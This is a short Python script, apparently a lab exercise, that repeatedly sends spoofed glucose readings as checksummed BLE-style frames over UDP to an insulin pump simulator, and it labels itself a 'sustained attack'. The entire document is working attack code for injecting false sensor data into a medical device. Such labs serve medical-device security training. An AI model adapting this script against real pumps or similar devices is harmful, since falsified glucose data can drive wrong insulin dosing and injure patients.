import socket
import time

PUMP_IP = "insulin-pump-simulator"
PUMP_PORT = 9999

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

mac_address = [0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF]
gatt_uuid = [0x2A, 0x18]
data_payload = [0xFF]

packet_body = bytearray(mac_address + gatt_uuid + data_payload)

checksum = 0
for byte in packet_body:
    checksum ^= byte

ble_frame = packet_body + bytearray([checksum])

print(f"[Level 2] Sustained attack started on {PUMP_IP}:{PUMP_PORT}...")
print(f"[Level 2] Packet includes XOR checksum: 0x{checksum:02X}")
print(f"[Level 2] Full frame ({len(ble_frame)} bytes): {ble_frame.hex()}")

try:
    while True:
        sock.sendto(ble_frame, (PUMP_IP, PUMP_PORT))
        print(f"[Level 2] Sent spoofed glucose: {data_payload[0]} mg/dL (checksum=0x{checksum:02X})")
        time.sleep(5)
except KeyboardInterrupt:
    print("\n[Level 2] Attack stopped")
